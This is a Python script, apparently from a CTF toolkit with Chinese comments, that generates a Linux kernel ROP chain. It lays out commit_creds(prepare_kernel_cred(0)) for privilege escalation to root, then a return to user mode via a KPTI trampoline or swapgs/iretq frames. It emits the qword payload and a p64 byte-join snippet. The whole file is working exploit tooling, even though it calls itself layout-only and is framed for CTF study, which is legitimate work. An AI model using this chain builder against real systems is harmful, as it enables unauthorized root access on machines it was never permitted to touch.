#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""chain_plan.py — 生成 commit_creds(prepare_kernel_cred(0)) 内核 ROP 链布局（qword 序列 + 注释）（CTFkit · 内核原创 · 第 16 轮）

把找好的 gadget/符号地址填进来，输出可直接照抄的 64 位链布局（JSON + 文本注释）：
  基础链: pop rdi; ret | 0 | prepare_kernel_cred | mov rdi, rax; ret | commit_creds
  返回用户态三选一：
    --kpti-trampoline（KPTI 开：swapgs_restore_regs_and_return_to_usermode+偏移 之后跟 2 个占位 + iret 帧 5 项）
    --swapgs-ret + --iretq（KPTI 关：swapgs; ret 后接 iretq 帧）
    都不给：只输出到 commit_creds（rop_only）
只算布局不做利用；地址要拿题目实际内核核对（配合 kernel_gadget_scan / kernel_elf_sections）。

用法示例：
    python scripts/kernel/chain_plan.py --pop-rdi 0xffffffff81000100 --mov-rdi-rax 0xffffffff81000110 \
        --prepare-kernel-cred 0xffffffff81012340 --commit-creds 0xffffffff81012400 \
        --kpti-trampoline 0xffffffff81c00f00 --user-rip 0x401000 --user-rsp 0x7ffd0000
"""
import argparse
import json
import sys


def hx(v: str):
    return int(v, 16)


def main():
    ap = argparse.ArgumentParser(description="生成 commit_creds(prepare_kernel_cred(0)) 内核 ROP 链布局（qword 列表 + 注释）",
                                 epilog="示例: chain_plan.py --pop-rdi 0xffffffff81000100 --mov-rdi-rax 0xffffffff81000110 --prepare-kernel-cred 0xffffffff81012340 --commit-creds 0xffffffff81012400 --swapgs-ret 0xffffffff81c00f00 --iretq 0xffffffff81000120 --user-rip 0x401000 --user-rsp 0x7ffd0000 --json")
    ap.add_argument("--pop-rdi", required=True, help="pop rdi; ret 地址")
    ap.add_argument("--mov-rdi-rax", required=True, help="mov rdi, rax; ret（或 mov rdi, rax; ...; ret）地址")
    ap.add_argument("--prepare-kernel-cred", required=True, help="prepare_kernel_cred 地址")
    ap.add_argument("--commit-creds", required=True, help="commit_creds 地址")
    ap.add_argument("--kpti-trampoline", default="", help="可选：KPTI trampoline 地址（swapgs_restore_regs_and_return_to_usermode+22）")
    ap.add_argument("--swapgs-ret", default="", help="可选（KPTI 关）：swapgs; ret 地址")
    ap.add_argument("--iretq", default="", help="可选（KPTI 关）：iretq 地址")
    ap.add_argument("--user-rip", default="0x0", help="回用户态入口地址（如 get_shell 函数）")
    ap.add_argument("--user-rsp", default="0x0", help="回用户态栈地址")
    ap.add_argument("--user-cs", default="0x33", help="用户态 CS（x86_64 通常 0x33）")
    ap.add_argument("--user-rflags", default="0x202", help="用户态 RFLAGS（通常 0x202）")
    ap.add_argument("--user-ss", default="0x2b", help="用户态 SS（x86_64 通常 0x2b）")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()

    def fail(msg, code=2):
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return code

    try:
        pop_rdi = hx(a.pop_rdi); mov_rdi_rax = hx(a.mov_rdi_rax)
        prep = hx(a.prepare_kernel_cred); commit = hx(a.commit_creds)
        tramp = hx(a.kpti_trampoline) if a.kpti_trampoline else None
        swapgs = hx(a.swapgs_ret) if a.swapgs_ret else None
        iretq = hx(a.iretq) if a.iretq else None
        u_rip, u_rsp, u_cs, u_fl, u_ss = hx(a.user_rip), hx(a.user_rsp), hx(a.user_cs), hx(a.user_rflags), hx(a.user_ss)
    except ValueError as e:
        return fail("地址要是十六进制数（0x...）: %s" % e)
    chain = []
    add = lambda v, note: chain.append({"idx": len(chain), "value": v, "note": note})
    add(pop_rdi, "pop rdi; ret")
    add(0, "rdi = 0（prepare_kernel_cred(0)）")
    add(prep, "call prepare_kernel_cred(0) → rax = new cred")
    add(mov_rdi_rax, "mov rdi, rax（把返回值搬到 rdi）")
    add(commit, "call commit_creds(cred) —— 当前线程变 root")
    if tramp is not None:
        mode = "kpti_trampoline"
        add(tramp, "swapgs_restore_regs_and_return_to_usermode + 偏移（KPTI trampoline）")
        add(0, "占位：trampoline 里会被 pop 进 rax")
        add(0, "占位：trampoline 里会被 pop 进 rdi")
        add(u_rip, "iret frame: RIP（用户态入口）")
        add(u_cs, "iret frame: CS")
        add(u_fl, "iret frame: RFLAGS")
        add(u_rsp, "iret frame: RSP（用户态栈）")
        add(u_ss, "iret frame: SS")
    elif swapgs is not None and iretq is not None:
        mode = "swapgs_iretq"
        add(swapgs, "swapgs; ret（KPTI 关时用）")
        add(iretq, "iretq")
        add(u_rip, "iret frame: RIP")
        add(u_cs, "iret frame: CS")
        add(u_fl, "iret frame: RFLAGS")
        add(u_rsp, "iret frame: RSP")
        add(u_ss, "iret frame: SS")
    else:
        mode = "rop_only"
        chain.append({"idx": len(chain), "value": None, "note": "警告：没给返回用户态方式（--kpti-trampoline 或 --swapgs-ret+--iretq）；只到 commit_creds"})
    vals = [c["value"] for c in chain if c["value"] is not None]
    hex_list = [("0x%x" % v) for v in vals]
    log = ["[内核 ROP 链] 模式=%s | qword %d 个" % (mode, len(vals)), "  载荷（小端 64 位，每行一个 qword）:"]
    for c in chain:
        if c["value"] is None:
            log.append("  # %s" % c["note"])
        else:
            log.append("  0x%x,   # [%d] %s" % (c["value"], c["idx"], c["note"]))
    log.append("  Python 拼字节: b\"\".join(p64(x) for x in [%s])" % ", ".join(hex_list))
    log.append("  （仅布局计算；gadget 是否真实存在用 kernel_gadget_scan 核对，KPTI 偏移随内核版本不同要自己确认）")
    payload = {"ok": True, "mode": mode, "qwords": len(vals), "chain": chain, "hex_list": hex_list}
    print(json.dumps(payload, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
    return 0


if __name__ == "__main__":
    sys.exit(main())